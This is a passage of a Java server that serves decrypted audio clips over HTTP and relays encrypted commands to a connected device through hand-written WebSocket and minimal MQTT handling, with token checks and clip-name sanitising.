                    clip.put("url", "/clips/" + name + "?t=" + Protocol.VIEWER_TOKEN);
                    synchronized (lock) {
                        clips.add(0, clip);
                        while (clips.size() > 200) clips.remove(clips.size() - 1);
                    }
                    broadcast(clip);
                    sendHttp(out, 200, "application/json", "{\"ok\":true}".getBytes(StandardCharsets.UTF_8));
                } catch (Exception e) {
                    sendHttp(out, 400, "application/json", "{\"error\":\"decrypt failed\"}".getBytes(StandardCharsets.UTF_8));
                }
            } else if (path.startsWith("/clips/")) {
                if (!isAnyToken(token)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                String name = safeClipName(path.substring("/clips/".length()));
                File f = new File(clipsDir, name);
                if (name.isEmpty() || !f.isFile()) { sendHttp(out, 404, "application/json", "{\"error\":\"not found\"}".getBytes(StandardCharsets.UTF_8)); return; }
                byte[] data = java.nio.file.Files.readAllBytes(f.toPath());
                sendHttp(out, 200, "audio/wav", data);
            } else if (path.equals("/geo")) {
                if (!isAnyToken(token)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                sendHttp(out, 200, "application/json", "{\"display_name\":\"\"}".getBytes(StandardCharsets.UTF_8));
            } else if (method.equalsIgnoreCase("GET") && assets != null) {
                String assetPath = path.equals("/") ? "index.html" : path.substring(1);
                try {
                    byte[] data = assets.read(assetPath);
                    String ct = assetPath.endsWith(".html") ? "text/html; charset=utf-8"
                            : assetPath.endsWith(".js") ? "application/javascript" : "application/octet-stream";
                    sendHttp(out, 200, ct, data);
                } catch (Exception e) {
                    sendHttp(out, 404, "application/json", "{\"error\":\"not found\"}".getBytes(StandardCharsets.UTF_8));
                }
            } else {
                sendHttp(out, 404, "application/json", "{\"error\":\"not found\"}".getBytes(StandardCharsets.UTF_8));
            }
        } catch (Exception ignored) {
        }
    }

    private static String safeClipName(String raw) {
        String n = raw == null ? "" : raw.trim();
        if (n.isEmpty() || n.length() > 128 || n.contains("/") || n.contains("\\") || n.equals(".") || n.equals("..")) return "";
        if (!n.contains(".")) n = n + ".wav";
        return n.replaceAll("[^A-Za-z0-9._-]", "_");
    }

    private static String first(Map<String, String> q, String... names) {
        for (String n : names) if (q.containsKey(n)) return q.get(n);
        return null;
    }

    private static Map<String, String> parseQuery(String raw) {
        Map<String, String> out = new HashMap<>();
        if (raw == null || raw.isEmpty()) return out;
        for (String pair : raw.split("&")) {
            int i = pair.indexOf('=');
            try {
                String k = URLDecoder.decode(i >= 0 ? pair.substring(0, i) : pair, "UTF-8");
                String v = i >= 0 ? URLDecoder.decode(pair.substring(i + 1), "UTF-8") : "";
                out.put(k, v);
            } catch (Exception ignored) {}
        }
        return out;
    }

    private static int parseInt(String s, int def) {
        try { return s == null ? def : Integer.parseInt(s.trim()); } catch (Exception e) { return def; }
    }

    private static boolean tokenEq(String a, String b) {
        if (a == null || b == null || a.length() != b.length()) return false;
        return MessageDigest.isEqual(a.getBytes(StandardCharsets.UTF_8), b.getBytes(StandardCharsets.UTF_8));
    }

    private static boolean isDeviceToken(String t) { return tokenEq(t, Protocol.DEVICE_TOKEN); }

    private static boolean isAnyToken(String t) {
        return tokenEq(t, Protocol.DEVICE_TOKEN) || tokenEq(t, Protocol.VIEWER_TOKEN) || tokenEq(t, Protocol.CONTROL_TOKEN);
    }

    private static String readLine(InputStream in) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        int c;
        boolean saw = false;
        while ((c = in.read()) >= 0) {
            saw = true;
            if (c == '\n') break;
            if (c != '\r') b.write(c);
            if (b.size() > 16 * 1024) break;
        }
        if (!saw && b.size() == 0) return null;
        return b.toString(StandardCharsets.UTF_8);
    }

    private static void sendHttp(OutputStream out, int status, String contentType, byte[] body) {
        try {
            String reason = status == 200 ? "OK" : status == 204 ? "No Content" : status == 400 ? "Bad Request"
                    : status == 403 ? "Forbidden" : status == 404 ? "Not Found" : status == 405 ? "Method Not Allowed"
                    : status == 413 ? "Payload Too Large" : "Error";
            String head = "HTTP/1.1 " + status + " " + reason + "\r\n"
                    + "Content-Type: " + contentType + "\r\n"
                    + "Content-Length: " + body.length + "\r\n"
                    + "Access-Control-Allow-Origin: *\r\n"
                    + "Access-Control-Allow-Headers: Authorization, Content-Type\r\n"
                    + "Access-Control-Allow-Methods: GET, POST, OPTIONS\r\n"
                    + "Connection: close\r\n\r\n";
            out.write(head.getBytes(StandardCharsets.US_ASCII));
            out.write(body);
            out.flush();
        } catch (Exception ignored) {}
    }

    // ---- WebSocket ----

    private void serveWs(WsConn conn, String token) throws Exception {
        boolean device = isDeviceToken(token);
        if (device) {
            deviceWs = conn;
            crypto.resetSession();
            mediaCrypto.resetSession();
            noteDeviceConnected();
            notifyState();
            try {
                conn.read((opcode, payload) -> {
                    if (opcode == 2 || opcode == 1) {
                        processRawDevice(payload, frame -> {
                            try { conn.sendBinary(frame); } catch (Exception ignored) {}
                        });
                    }
                });
            } finally {
                if (deviceWs == conn) deviceWs = null;
                notifyState();
            }
        } else {
            viewers.add(conn);
            try {
                conn.sendText(snapshot().toString());
                conn.read((opcode, payload) -> {
                    if (opcode != 1 && opcode != 2) return;
                    try {
                        JSONObject m = new JSONObject(new String(payload, StandardCharsets.UTF_8));
                        if ("cmd".equals(m.optString("type"))) routeCommand(m);
                    } catch (Exception ignored) {}
                });
            } finally {
                viewers.remove(conn);
            }
        }
    }

    public boolean sendCommandToDevice(JSONObject m) {
        try {
            boolean sent = routeCommand(m);
            if (!sent) addDiag("cmd dropped, no device: " + m.optString("cmd", m.optString("type", "?")));
            return sent;
        } catch (Exception e) {
            try { addDiag("cmd failed: " + e.getClass().getSimpleName() + ": " + e.getMessage()); } catch (Exception ignored) {}
            return false;
        }
    }

    private boolean routeCommand(JSONObject m) throws Exception {
        if (!m.has("id")) m.put("id", "cmd-" + System.nanoTime());
        byte[] sealed = crypto.sealMessage(m, 1);
        WsConn d = deviceWs;
        if (d != null) {
            try { d.sendBinary(sealed); packetsOut.incrementAndGet(); return true; }
            catch (Exception e) { addDiag("cmd ws send failed: " + e.getClass().getSimpleName() + ": " + e.getMessage()); }
        }
        boolean sent = false;
        for (MqttConn c : mqttClients) {
            if (c.topics.isEmpty()) continue;
            try {
                if (c.sendPublish(c.topics.iterator().next(), sealed)) { packetsOut.incrementAndGet(); sent = true; }
            } catch (Exception e) { addDiag("cmd mqtt send failed: " + e.getClass().getSimpleName() + ": " + e.getMessage()); }
        }
        return sent;
    }

    private final class WsConn {
        final Socket socket;
        final InputStream in;
        final OutputStream out;
        volatile boolean open = true;

        WsConn(Socket socket, InputStream in, OutputStream out) {
            this.socket = socket; this.in = in; this.out = out;
        }

        interface FrameHandler { void onFrame(int opcode, byte[] payload) throws Exception; }

        void read(FrameHandler handler) throws Exception {
            while (open) {
                int b0 = in.read();
                if (b0 < 0) break;
                int b1 = in.read();
                if (b1 < 0) break;
                int opcode = b0 & 0x0f;
                boolean masked = (b1 & 0x80) != 0;
                long len = b1 & 0x7f;
                if (len == 126) {
                    int hi = in.read(), lo = in.read();
                    if (hi < 0 || lo < 0) break;
                    len = (hi << 8) | lo;
                } else if (len == 127) {
                    len = 0;
                    for (int i = 0; i < 8; i++) { int x = in.read(); if (x < 0) return; len = (len << 8) | x; }
                }
                if (len > MAX_BODY_BYTES) {
                    int c = ingestOversized.incrementAndGet();
                    try { addDiag("ingest oversize ws bytes=" + len + " max=" + MAX_BODY_BYTES + " count=" + c); } catch (Exception ignored) {}
                    try { sendFrame(8, new byte[0]); } catch (Exception ignored) {}
                    break;
                }
                byte[] mask = new byte[4];
                if (masked) readFully(in, mask);
                byte[] payload = new byte[(int) len];
                readFully(in, payload);
                if (masked) for (int i = 0; i < payload.length; i++) payload[i] ^= mask[i % 4];
                if (opcode == 8) { try { sendFrame(8, new byte[0]); } catch (Exception ignored) {} break; }
                if (opcode == 9) { sendFrame(10, payload); continue; }
                if (opcode == 10) continue;
                if (opcode == 1 || opcode == 2) handler.onFrame(opcode, payload);
            }
            open = false;
            try { socket.close(); } catch (Exception ignored) {}
        }

        synchronized void sendFrame(int opcode, byte[] payload) throws IOException {
            ByteArrayOutputStream h = new ByteArrayOutputStream();
            h.write(0x80 | (opcode & 0x0f));
            int len = payload.length;
            if (len < 126) h.write(len);
            else if (len < 65536) { h.write(126); h.write((len >> 8) & 0xff); h.write(len & 0xff); }
            else { h.write(127); for (int i = 7; i >= 0; i--) h.write((int) ((long) len >> (8 * i)) & 0xff); }
            out.write(h.toByteArray());
            out.write(payload);
            out.flush();
        }

        void sendText(String s) throws IOException { sendFrame(1, s.getBytes(StandardCharsets.UTF_8)); }
        void sendBinary(byte[] b) throws IOException { sendFrame(2, b); }
    }

    private static void readFully(InputStream in, byte[] buf) throws IOException {
        int off = 0;
        while (off < buf.length) {
            int r = in.read(buf, off, buf.length - off);
            if (r < 0) throw new IOException("eof");
            off += r;
        }
    }

    // ---- minimal MQTT over WebSocket ----

    private final class MqttConn {
        final WsConn ws;
        final Set<String> topics = new HashSet<>();
        final ByteArrayOutputStream rx = new ByteArrayOutputStream();

        MqttConn(WsConn ws) { this.ws = ws; }

        synchronized boolean sendPublish(String topic, byte[] payload) {
            try {
                ByteArrayOutputStream body = new ByteArrayOutputStream();
                byte[] tb = topic.getBytes(StandardCharsets.UTF_8);
                body.write((tb.length >> 8) & 0xff); body.write(tb.length & 0xff); body.write(tb);
                body.write(payload);
                byte[] b = body.toByteArray();
                ByteArrayOutputStream p = new ByteArrayOutputStream();
                p.write(0x30);
                writeRemaining(p, b.length);
                p.write(b);
                ws.sendBinary(p.toByteArray());
                return true;
            } catch (Exception ignored) {
                return false;
            }
        }
    }

    private void serveMqtt(WsConn ws, String token) throws Exception {
        boolean device = isDeviceToken(token);
        MqttConn client = new MqttConn(ws);
        if (device) {
            mqttClients.add(client);
            crypto.resetSession();
            mediaCrypto.resetSession();
            noteDeviceConnected();
            notifyState();
        }
        try {
            ws.read((opcode, payload) -> {
                if (opcode != 2) return;
                client.rx.write(payload);
                byte[] all = client.rx.toByteArray();
                int off = 0;
                while (off + 2 <= all.length) {
                    int type = (all[off] & 0xff) >> 4;
                    int flags = all[off] & 0x0f;
                    int mult = 1, len = 0, idx = off + 1, used = 0;
                    boolean done = false;
                    while (idx < all.length && used < 4) {
                        int b = all[idx++] & 0xff; used++;
                        len += (b & 0x7f) * mult;
                        if ((b & 0x80) == 0) { done = true; break; }
                        mult *= 128;
                    }
                    if (!done || idx + len > all.length) break;
                    byte[] body = java.util.Arrays.copyOfRange(all, idx, idx + len);
                    handleMqttPacket(client, type, flags, body);
                    off = idx + len;
                }
                client.rx.reset();
                if (off < all.length) client.rx.write(java.util.Arrays.copyOfRange(all, off, all.length));
            });
        } finally {
            if (device) {
                mqttClients.remove(client);
                notifyState();
            }
        }
    }

    private void handleMqttPacket(MqttConn client, int type, int flags, byte[] body) {
        if (type == 1) {
            try { client.ws.sendBinary(new byte[]{0x20, 0x02, 0x00, 0x00}); } catch (Exception ignored) {}
        } else if (type == 8 && body.length >= 2) {
            int pidHi = body[0] & 0xff, pidLo = body[1] & 0xff;
            int pos = 2;
            ByteArrayOutputStream codes = new ByteArrayOutputStream();
            while (pos + 2 <= body.length) {
                int tl = ((body[pos] & 0xff) << 8) | (body[pos + 1] & 0xff);
                pos += 2;
                if (pos + tl + 1 > body.length) break;
                String topic = new String(body, pos, tl, StandardCharsets.UTF_8);
                pos += tl;
                int qos = body[pos++] & 0x03;
                client.topics.add(topic);
                codes.write(qos > 0 ? 1 : 0);
            }
            byte[] c = codes.toByteArray();
            byte[] ack = new byte[2 + c.length];
            ack[0] = (byte) pidHi; ack[1] = (byte) pidLo;
            System.arraycopy(c, 0, ack, 2, c.length);
            try { client.ws.sendBinary(mqttFrame(9, 0, ack)); } catch (Exception ignored) {}
        } else if (type == 3) {
            int qos = (flags >> 1) & 0x03;
            if (body.length < 2) return;
            int tl = ((body[0] & 0xff) << 8) | (body[1] & 0xff);
            int pos = 2;
            if (pos + tl > body.length) return;
            String topic = new String(body, pos, tl, StandardCharsets.UTF_8);
            pos += tl;
            if (qos > 0) {
                if (pos + 2 > body.length) return;
                byte[] puback = mqttFrame(4, 0, new byte[]{body[pos], body[pos + 1]});
                try { client.ws.sendBinary(puback); } catch (Exception ignored) {}
                pos += 2;
            }
            byte[] payload = java.util.Arrays.copyOfRange(body, pos, body.length);
            if (topic.endsWith("/up")) {
                String down = topic.substring(0, topic.length() - 3) + "/down";
                processRawDevice(payload, frame -> {
                    for (MqttConn c : mqttClients) {
                        if (c.topics.contains(down)) c.sendPublish(down, frame);
                    }
                });
            }
        } else if (type == 12) {
            try { client.ws.sendBinary(new byte[]{(byte) 0xd0, 0x00}); } catch (Exception ignored) {}
        }
    }

    private static byte[] mqttFrame(int type, int flags, byte[] body) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write((type << 4) | (flags & 0x0f));
        writeRemaining(out, body.length);
        out.write(body, 0, body.length);
        return out.toByteArray();
    }

    private static void writeRemaining(ByteArrayOutputStream out, int n) {
        int x = n;
        do {
            int b = x % 128;
            x /= 128;
            if (x > 0) b |= 0x80;
            out.write(b);
        } while (x > 0);
    }
}
